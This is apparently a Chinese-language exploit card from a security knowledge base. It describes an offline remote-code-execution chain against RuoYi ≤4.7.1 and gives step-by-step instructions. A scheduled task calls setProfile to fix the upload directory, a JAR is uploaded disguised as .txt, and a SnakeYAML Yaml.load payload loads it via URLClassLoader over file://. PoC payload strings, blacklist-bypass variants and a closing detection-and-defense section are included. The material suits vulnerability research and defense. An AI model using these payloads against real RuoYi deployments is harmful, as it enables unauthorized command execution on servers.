---
id: web-java-rce-ruoyi-offline-snakeyaml-upload-setprofile-file
title: RuoYi ≤4.7.1 不出网 RCE：setProfile 固定上传目录 + /common/upload 上传 JAR 改名 txt + SnakeYAML file 协议 URLClassLoader 本地加载
type: scenario
domain: web
path: web/java/rce
technique: ruoyi-offline-snakeyaml-file-urlclassloader-setprofile-upload
aliases:
- 若依不出网 RCE
- file 协议加载 jar
- setProfile 改上传目录
- SnakeYAML 本地 jar
- 定时任务无回连利用
tags:
- java
- ruoyi
- quartz
- invoke-target
- snakeyaml
- file-protocol
- urlclassloader
- file-upload
- offline-rce
- rce
cve: []
severity: critical
confidence: medium
status: verified
affected_versions: < 4.7.2（原文分节：<4.6.2 无限制；4.6.2–4.7.1 协议黑名单不拦 file://；4.7.2 起 JOB_ERROR_STR 加入 org.yaml.snakeyaml）
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V842
  verified_at: '2026-11-16T03:17:38+08:00'
  notes: 已对照原文与全部图片核对；上传响应与setProfile截图一致，未本地复现
---

## 一句话结论

目标不出网时，RuoYi 4.7.1 及之前仍可 RCE：先用定时任务调用 `com.ruoyi.common.config.RuoYiConfig.setProfile('<已知目录>')` 把全局上传根目录改成攻击者可预期的路径，通过 `/common/upload` 上传 JAR 内容但命名为 .txt 的文件，再调用 `org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["file://<绝对路径>"]]]]')`，由 URLClassLoader 从本地 file:// 读取该 JAR 并经 SPI 实例化，构造函数执行命令。

## 原理

- SnakeYAML 不安全解析：`Yaml.load` 默认构造器允许 `!!` 全局标签。`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["file://..."]]]]` 会以攻击者给定的 URLClassLoader 实例化 `ScriptEngineManager`；其初始化经 `ServiceLoader` 读取 JAR 内 `META-INF/services/javax.script.ScriptEngineFactory`，实例化实现类时执行构造代码。
- 不出网关键：URL 使用 `file://` 指向应用本机已落地的 JAR。`URLClassLoader` 不校验扩展名，因此上传为 .txt 的 JAR 也能被当 JAR 加载。
- 上传根目录默认由配置 `ruoyi.profile` 决定（官方示例 Windows 为 `D:/ruoyi/uploadPath`，Linux 为 `/home/ruoyi/uploadPath`），生产环境常被改到未知路径，导致上传后拿不到绝对路径；`RuoYiConfig` 是 public 类、有 public 无参构造，`setProfile(String)` 是 public 方法且改写静态字段，可通过定时任务反射调用，把上传目录固定为已知路径（如 `E:/test`），此后上传落点可预测为 `<profile>/upload/yyyy/MM/dd/<uuid>.txt`。
- 版本适用：<4.6.2 无任何检查；4.6.2–4.7.1 只拦 rmi、ldap、http(s) 协议前缀（file 不在内）且未设类名黑名单，`org.yaml.snakeyaml` 可用；4.7.2 起 JOB_ERROR_STR 才加入 `org.yaml.snakeyaml`。
- 为什么不用 SnakeYAML 自带的写文件 payload：该入口把参数按逗号切分、参数取到第一个右括号为止，且 SnakeYAML 字符串不支持 unicode/十六进制编码，构造受限；file:// + 上传 JAR 的路线更稳定。

## 触发条件

- RuoYi ≤4.7.1；classpath 存在 SnakeYAML。
- 攻击者拥有定时任务与文件上传权限（admin）。
- 能确定上传后的绝对路径（用 setProfile 固定目录，或已知默认目录/路径枚举）。
- 无需目标出网；应用进程对上传文件可读。

## 利用步骤

1. 准备 yaml-payload JAR：实现 `javax.script.ScriptEngineFactory`（构造方法中执行命令），打包并注册 `META-INF/services/javax.script.ScriptEngineFactory`，文件改名为 .txt。
2. 新增并运行任务 `com.ruoyi.common.config.RuoYiConfig.setProfile('E:/test')`（Linux 用 `/tmp/xxx` 等已知目录）。
3. 通过 `/common/upload` 上传该 .txt（multipart），从响应或目录规则得到绝对路径 `E:/test/upload/yyyy/MM/dd/<uuid>.txt`。
4. 新增并运行任务 `invokeTarget=org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["file:///E:/test/upload/.../xxx.txt"]]]]')`。
5. 命令以应用进程身份执行；清理任务与上传文件。

## PoC

```text
com.ruoyi.common.config.RuoYiConfig.setProfile('E:/test')

org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["file://上传的绝对路径"]]]]')
```

```text
Windows 绝对路径形如：file:///E:/test/upload/2026/11/16/<uuid>.txt
Linux 绝对路径形如：file:///tmp/upload/2026/11/16/<uuid>.txt
```

## 变体与关联

- 若后续版本把 `com.ruoyi.common.config` 加入 JOB_ERROR_STR、setProfile 不可再调用，仍可改用已知默认上传目录、其他可写目录或其它修改配置的 Bean 方法。
- 同版本也可用 `ftp:`、`jar:` 等未被拦的协议，或 ldaps 出网绕过；本卡针对完全不出网场景。
- 关联：[[web-java-rce-ruoyi-job-invoke-target-reflection-snakeyaml]]（SnakeYAML 出网基础链与反射入口）、[[web-java-framework-ruoyi-setprofile-download-resource-arbitrary-read]]（setProfile 改写全局上传目录的原语）、[[web-java-rce-ruoyi-job-single-quote-protocol-blacklist-bypass-jndi]]（同版本协议黑名单的单引号绕过）。

## 检测与防御

- 检测：invokeTarget 含 `RuoYiConfig.setProfile` 或 `org.yaml.snakeyaml`；参数含 `file://`；上传目录出现以 txt 等文本后缀命名但文件头为 `PK\x03\x04`（JAR/ZIP 魔数）的文件；同一账号连续「改 profile → 上传 → 加任务 → 立即运行」。
- 修复：升级 4.7.2+（类名黑名单）及后续白名单版本；上传接口按扩展名与文件魔数双重校验并强制重命名；禁止定时任务反射调用配置类 setter。
- 加固：定时任务权限最小化；上传目录独立低权限、定期清理；对应用进程可读的任意路径做 JAR 加载的行为监控。
